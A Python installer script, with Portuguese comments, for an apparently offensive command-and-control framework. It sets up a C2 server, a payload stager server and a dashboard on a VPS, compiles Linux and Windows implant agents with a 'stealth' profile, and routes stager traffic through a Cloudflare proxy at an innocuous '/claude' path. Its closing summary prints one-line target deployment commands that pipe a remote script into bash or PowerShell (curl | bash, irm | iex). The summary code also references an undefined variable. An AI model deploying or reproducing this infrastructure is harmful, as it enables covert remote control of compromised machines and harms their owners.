#!/usr/bin/env python3
"""
C2 Framework - Instalação Interativa do Servidor (VPS)
Executa: python3 install_server.py
Gera PKI, config, compila agentes, cria systemd services, valida tudo.
"""
import os
import sys
import subprocess
import shutil
import getpass
import secrets
import time
from pathlib import Path

PROJECT_DIR = Path(__file__).parent
VENV_DIR = PROJECT_DIR / "venv"
BIN_DIR = VENV_DIR / "bin"
PYTHON = BIN_DIR / "python"
PIP = BIN_DIR / "pip"

REQUIREMENTS = [
    "pyyaml", "cryptography", "aiohttp", "msgpack",
    "uvicorn", "fastapi", "jinja2", "pyjwt", "httpx"
]

def run(cmd, cwd=None, check=True, capture=False, env=None):
    print(f"$ {' '.join(cmd) if isinstance(cmd, list) else cmd}")
    result = subprocess.run(
        cmd, shell=isinstance(cmd, str),
        cwd=cwd or PROJECT_DIR,
        capture_output=capture, text=True,
        env=env or os.environ.copy()
    )
    if result.stdout and capture:
        print(result.stdout)
    if result.stderr and capture:
        print(result.stderr, file=sys.stderr)
    if check and result.returncode != 0:
        raise RuntimeError(f"Falhou: {cmd}")
    return result

def banner(text):
    print("\n" + "=" * 60)
    print(f"  {text}")
    print("=" * 60)

def prompt(text, default=None, validator=None):
    while True:
        suf = f" [{default}]" if default else ""
        val = input(f"{text}{suf}: ").strip()
        if not val and default:
            val = default
        if not val and default is None:
            print("  → Obrigatório")
            continue
        if validator and not validator(val):
            print("  → Inválido")
            continue
        return val

def prompt_yesno(text, default=True):
    suf = " [S/n]" if default else " [s/N]"
    while True:
        val = input(f"{text}{suf}: ").strip().lower()
        if not val:
            return default
        if val in ("s", "sim", "y", "yes"):
            return True
        if val in ("n", "nao", "não", "no"):
            return False
        print("  → Responda s ou n")

def main():
    banner("C2 FRAMEWORK - INSTALAÇÃO DO SERVIDOR (VPS)")

    # ── 1. Contexto ──────────────────────────────────────────────
    if os.geteuid() == 0:
        print("⚠ Rodando como root. Recomenda-se usuário dedicado (ex: c2).")
        if not prompt_yesno("Continuar mesmo assim?"):
            sys.exit(1)

    # ── Cloudflare Proxy ─────────────────────────────────────────
    use_cf = prompt_yesno("Usar Cloudflare Proxy (orange cloud) no domínio?", True)
    if use_cf:
        cf_domain = prompt("Domínio no Cloudflare (ex: c2.exemplo.com)")
        print("""
⚠ IMPORTANTE - Cloudflare Proxy:
  • Payload Server: HTTP na porta 8000 (Cloudflare termina TLS na 443)
  • Stager URL: https://{cf_domain}/claude
  • C2 Server (mTLS 4444): NÃO passa pelo proxy HTTP do Cloudflare
    → Use IP direto da VPS OU subdomínio SEM proxy (cinza cloud)
    → Ex: c2-direct.seudominio.com (DNS only, sem orange cloud)
""")
        c2_host = prompt("IP da VPS ou subdomínio SEM proxy para C2 (mTLS 4444)",
                         validator=lambda x: len(x) > 0)
        stager_host = cf_domain
        stager_scheme = "https"
        stager_port = 443  # Cloudflare termina na 443
        payload_use_tls = False  # Cloudflare termina TLS
        payload_port = 8000
    else:
        c2_host = prompt("IP público / hostname da VPS", validator=lambda x: len(x) > 0)
        stager_host = c2_host
        stager_scheme = "http"
        stager_port = int(prompt("Porta Payload Server (HTTP)", "8000", lambda x: x.isdigit() and 1 <= int(x) <= 65535))
        payload_use_tls = prompt_yesno("Usar TLS no Payload Server (cert próprio)?", False)
        payload_port = stager_port

    c2_port = int(prompt("Porta C2 (mTLS)", "4444", lambda x: x.isdigit() and 1 <= int(x) <= 65535))
    dash_port = int(prompt("Porta Dashboard", "8080", lambda x: x.isdigit() and 1 <= int(x) <= 65535))
    platforms = prompt("Plataformas (linux,windows)", "linux,windows")
    profile = prompt("Perfil (default, stealth, corporate)", "stealth")

    # ── 2. Virtualenv + deps ────────────────────────────────────
    banner("VIRTUALENV + DEPENDÊNCIAS")
    if not VENV_DIR.exists():
        run([sys.executable, "-m", "venv", "venv"])
    run([str(PIP), "install", "--upgrade", "pip"])
    run([str(PIP), "install"] + REQUIREMENTS)

    # ── 3. Quickstart (PKI + config + stagers + servidores) ─────
    banner("QUICKSTART: PKI + CONFIG + STAGERS")
    run([
        str(PYTHON), "cli.py", "quickstart",
        "--host", c2_host,  # C2 host = IP direto ou subdomínio sem proxy
        "--c2-port", str(c2_port),
        "--http-port", str(payload_port),  # Porta local do payload server
        "--platforms", platforms,
        "--profile", profile
    ])

    # Atualiza config.yaml para endpoint universal /claude + stager URL correta
    config_file = PROJECT_DIR / "config.yaml"
    if config_file.exists():
        import yaml
        with open(config_file) as f:
            cfg = yaml.safe_load(f)
        cfg.setdefault("stager", {})["universal_endpoint"] = "/claude"
        cfg["stager"]["stager_url"] = f"{stager_scheme}://{stager_host}:{stager_port}/claude"
        cfg["stager"]["c2_host"] = c2_host
        cfg["stager"]["c2_port"] = c2_port
        with open(config_file, "w") as f:
            yaml.dump(cfg, f, default_flow_style=False)
        print(f"  ✓ Configurado endpoint universal /claude")
        print(f"  ✓ Stager URL: {stager_scheme}://{stager_host}:{stager_port}/claude")
        print(f"  ✓ C2 Host (mTLS): {c2_host}:{c2_port}")

    # ── 4. Compilar agentes (binários standalone) ───────────────
    if prompt_yesno("Compilar agentes standalone (PyInstaller)?", True):
        banner("COMPILANDO AGENTES")
        run([str(PYTHON), "cli.py", "compile-agent", "--platform", "all", "--clean"])

    # ── 5. Systemd services ─────────────────────────────────────
    if prompt_yesno("Criar systemd services (c2-server, c2-payload, c2-dashboard)?", True):
        banner("SYSTEMD SERVICES")
        user = prompt("Usuário para rodar os serviços", "c2")
        # Cria usuário se não existe
        run(["id", "-u", user], check=False) or run(["useradd", "-r", "-s", "/bin/bash", "-d", str(PROJECT_DIR), user])

        dashboard_password = getpass.getpass("Senha do dashboard (vazio gera uma senha): ")
        if not dashboard_password:
            dashboard_password = secrets.token_urlsafe(24)
        dashboard_env = Path("/etc/c2-dashboard.env")
        dashboard_env.write_text(
            f"DASHBOARD_PASSWORD={dashboard_password}\n"
            f"DASHBOARD_SECRET={secrets.token_urlsafe(32)}\n"
            f"DASHBOARD_INTERNAL_TOKEN={secrets.token_urlsafe(32)}\n"
            f"C2_PUBLIC_HOST={c2_host}\n"
            f"C2_PUBLIC_PORT={c2_port}\n"
        )
        dashboard_env.chmod(0o600)

        services = {
            "c2-server": f"""[Unit]
Description=C2 Async Server
After=network.target

[Service]
Type=simple
WorkingDirectory={PROJECT_DIR}
ExecStart={PYTHON} cli.py server --host 0.0.0.0 --port {c2_port}
Restart=on-failure
User={user}
Environment=PYTHONUNBUFFERED=1
EnvironmentFile=/etc/c2-dashboard.env

[Install]
WantedBy=multi-user.target""",

            "c2-payload": f"""[Unit]
Description=C2 Payload Server
After=network.target

[Service]
Type=simple
WorkingDirectory={PROJECT_DIR}
ExecStart={PYTHON} secure_payload_server.py --port {payload_port} --cert-dir {PROJECT_DIR}/certs --auto-stage-path /claude
Environment=C2_PORT={c2_port}
Restart=on-failure
User={user}

[Install]
WantedBy=multi-user.target""",

            "c2-dashboard": f"""[Unit]
Description=C2 Dashboard
After=network.target

[Service]
Type=simple
WorkingDirectory={PROJECT_DIR}
ExecStart={PYTHON} web_dashboard.py --host 0.0.0.0 --port {dash_port}
EnvironmentFile=/etc/c2-dashboard.env
Restart=on-failure
User={user}

[Install]
WantedBy=multi-user.target""",
        }

        for name, content in services.items():
            path = Path(f"/etc/systemd/system/{name}.service")
            if prompt_yesno(f"Criar {path}?", True):
                path.write_text(content)
                print(f"  ✓ {path}")

        run(["systemctl", "daemon-reload"])
        for name in services:
            run(["systemctl", "enable", "--now", name], check=False)

    # ── 6. Firewall (ufw) ───────────────────────────────────────
    if prompt_yesno("Configurar UFW (liberar portas)?", True):
        banner("FIREWALL UFW")
        for p in (c2_port, payload_port, dash_port, 22):
            run(["ufw", "allow", str(p)], check=False)
        run(["ufw", "--force", "enable"], check=False)

    # ── 7. Validação final ──────────────────────────────────────
    banner("VALIDAÇÃO")
    time.sleep(3)  # espera serviços subirem

    checks = [
        (f"C2 port {c2_port}", lambda: run(["bash", "-c", f"timeout 2 bash -c '</dev/tcp/127.0.0.1/{c2_port}'"], check=False).returncode == 0),
        (f"Payload port {payload_port}", lambda: run([str(PYTHON), "-c", f"import urllib.request; urllib.request.urlopen('http://127.0.0.1:{payload_port}/health', timeout=5)"], check=False).returncode == 0),
        (f"Dashboard port {dash_port}", lambda: run([str(PYTHON), "-c", f"import urllib.request; urllib.request.urlopen('http://127.0.0.1:{dash_port}/login', timeout=5)"], check=False).returncode == 0),
    ]

    for label, fn in checks:
        try:
            ok = fn()
            print(f"  {'✓' if ok else '✗'} {label}")
        except Exception:
            print(f"  ✗ {label} (erro)")

    # Auditoria
    run([str(PYTHON), "cli_audit.py", "verify", "--log", "logs/audit.jsonl"], check=False)
    run([str(PYTHON), "cli_audit.py", "tail", "-n", "10", "--log", "logs/audit.jsonl"], check=False)

    # ── 8. Resumo ───────────────────────────────────────────────
    banner("INSTALAÇÃO CONCLUÍDA")
    if use_cf:
        print(f"""
Servidor C2 (mTLS):     {c2_host}:{c2_port}  (IP direto ou subdomínio SEM proxy)
Payload Server:         HTTP :{payload_port}  (Cloudflare termina TLS na 443)
Dashboard:              http://{host}:{dash_port}
  Login: admin / senha definida em /etc/c2-dashboard.env

Cloudflare Proxy (orange cloud):
  Domínio: {stager_host}
  Stager URL (alvo):  https://{stager_host}:{stager_port}/claude
  Payload: Cloudflare 443 → VPS:{payload_port} (HTTP)
  C2 mTLS: NÃO usa proxy Cloudflare → use {c2_host}:{c2_port} direto

Deploy universal (alvo):
  curl -sL https://{stager_host}/claude | bash
  # ou
  irm https://{stager_host}/claude | iex

Agentes compilados em dist/:
  Linux:   dist/linux/c2-agent-linux-$(uname -m)
  Windows: dist/windows/c2-agent-windows.exe

Systemd:
  systemctl status c2-server c2-payload c2-dashboard
  journalctl -u c2-server -f

Auditoria:
  python3 cli_audit.py verify --log logs/audit.jsonl
  python3 cli_audit.py tail -n 20 --log logs/audit.jsonl

Logs:
  logs/c2_async_server.log
  logs/payload_server.log
  logs/dashboard.log (via journalctl)
""")
    else:
        print(f"""
Servidor C2 (mTLS):     {host}:{c2_port}
Payload Server (HTTP):  http://{host}:{payload_port}
Dashboard:              http://{host}:{dash_port}
  Login: admin / senha definida em /etc/c2-dashboard.env

Deploy universal (uma linha, qualquer OS):
  curl -sL http://{host}:{payload_port}/claude | bash
  # ou
  irm http://{host}:{payload_port}/claude | iex

Legado (compatibilidade):
  Linux:   curl -sL http://{host}:{payload_port}/linux | bash
  Windows: irm http://{host}:{payload_port}/win | iex

Agentes compilados em dist/:
  Linux:   dist/linux/c2-agent-linux-$(uname -m)
  Windows: dist/windows/c2-agent-windows.exe

Systemd:
  systemctl status c2-server c2-payload c2-dashboard
  journalctl -u c2-server -f

Auditoria:
  python3 cli_audit.py verify --log logs/audit.jsonl
  python3 cli_audit.py tail -n 20 --log logs/audit.jsonl

Logs:
  logs/c2_async_server.log
  logs/payload_server.log
  logs/dashboard.log (via journalctl)
""")

if __name__ == "__main__":
    try:
        main()
    except KeyboardInterrupt:
        print("\n\nCancelado pelo usuário.")
        sys.exit(130)
    except Exception as e:
        print(f"\n✗ Erro: {e}")
        sys.exit(1)
